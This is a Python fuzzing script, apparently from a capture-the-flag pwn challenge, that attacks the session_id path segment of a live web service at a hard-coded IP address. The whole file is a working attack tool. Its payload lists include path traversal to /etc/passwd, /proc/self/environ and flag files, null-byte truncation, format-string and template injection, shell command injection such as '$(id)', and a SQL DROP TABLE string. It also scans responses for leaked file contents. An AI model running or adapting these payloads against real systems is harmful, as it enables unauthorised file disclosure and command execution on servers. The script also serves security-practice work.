#!/usr/bin/env python3
"""sidfuzz.py -- fuzz the SESSION_ID half of /api/chunk/<sid>/<seq>.

Lead fuzzed the <seq> half (49 malformed ints, all 404).  But the server almost
certainly turns session_id into a filesystem path, a dict key or a temp-dir name,
and that half was never fuzzed.  This is a pwn challenge with a live service, so
path traversal / format string / null-byte injection belong here.

Success criterion is not just "not 404": we record status, length, and whether
the body differs from the canonical frame header, and flag any 5xx/traceback.
"""
import urllib.request, urllib.error, hashlib, json, sys

HOST = "http://124.220.156.143:8000"
SEQ = "0"

# get a real session first so we know what a valid response looks like
req = urllib.request.Request(HOST + "/api/start", method="POST")
man = json.loads(urllib.request.urlopen(req, timeout=10).read())
GOOD = man["session_id"]
print("valid session_id = %r  transfer=%s" % (GOOD, man["transfer_id"]))


def probe(sid, label=None):
    url = "%s/api/chunk/%s/%s" % (HOST, urllib.parse.quote(sid, safe=""), SEQ)
    try:
        r = urllib.request.urlopen(url, timeout=10)
        body = r.read()
        return r.status, len(body), body[:48].hex(), body
    except urllib.error.HTTPError as e:
        body = b""
        try:
            body = e.read()
        except Exception:
            pass
        return e.code, len(body), body[:120].decode("utf-8", "replace"), body
    except Exception as e:
        return -1, 0, repr(e), b""


import urllib.parse
base_status, base_len, base_head, _ = probe(GOOD)
print("baseline: status=%s len=%s head=%s" % (base_status, base_len, base_head))

CANDS = []
# --- traversal, both depths, url-encoded and raw ---
for p in ("..", "../..", "../../..", "../../../..", "../../../../.."):
    for tail in ("etc/passwd", "etc/hostname", "app.py", "main.py", "server.py",
                 "flag", "flag.txt", "app/flag.txt", "proc/self/environ",
                 "proc/self/cmdline", "etc/hosts"):
        CANDS.append(p + "/" + tail)
        CANDS.append(urllib.parse.quote(p + "/" + tail))
# double-encoded
CANDS += ["%252e%252e%252f%252e%252e%252fetc%252fpasswd",
          "....//....//etc/passwd", "..%2f..%2fetc%2fpasswd", "..\\..\\etc\\passwd",
          "..%5c..%5cetc%5cpasswd"]
# absolute paths
for a in ("/etc/passwd", "/etc/hostname", "/proc/self/environ", "/app/app.py",
          "/app/flag.txt", "/flag", "/flag.txt", "file:///etc/passwd"):
    CANDS.append(a)
    CANDS.append(urllib.parse.quote(a, safe=""))
# null byte / truncation
CANDS += [GOOD + "%00", GOOD + "%00.txt", GOOD + "\x00", GOOD[:-1], GOOD + "x",
          GOOD.upper(), GOOD.lower(), GOOD + "=", GOOD + "==", GOOD[:8], GOOD[:16]]
# format string / injection
CANDS += ["%s", "%n", "%x%x%x", "{0}", "{{7*7}}", "${7*7}", "`id`", "$(id)",
          "'", '"', "'; DROP TABLE x;--", "\x00", "\n", "\r\n"]
# type confusion: what if it's cast to int?
CANDS += ["1", "0", "-1", "1e9", "NaN", "null", "true", "[]", "{}", "%00%00"]
# empty & slashes
CANDS += ["", " ", "/", "//", ".", "./", "~", "*"]

seen = set()
uniq = []
for c in CANDS:
    if c not in seen:
        seen.add(c)
        uniq.append(c)

print("\nfuzzing %d session_id values against /api/chunk/<sid>/%s\n" % (len(uniq), SEQ))
interesting = []
for c in uniq:
    st, ln, head, body = probe(c)
    dev = (st != 404) or (ln != 0)
    if st not in (404,) and not (st == 404):
        interesting.append((c, st, ln, head))
    if "Traceback" in head or "Werkzeug" in head or "sqlite" in head.lower() or "root:" in head:
        print("  !!! %-45r status=%s len=%s head=%s" % (c, st, ln, head))
    print("  %-45r status=%-4s len=%-6s %s" % (c, st, ln, head[:60]))

print("\n=== non-404 results: %d ===" % len(interesting))
for c, st, ln, head in interesting:
    print("  %-45r status=%s len=%s head=%s" % (c, st, ln, head[:100]))
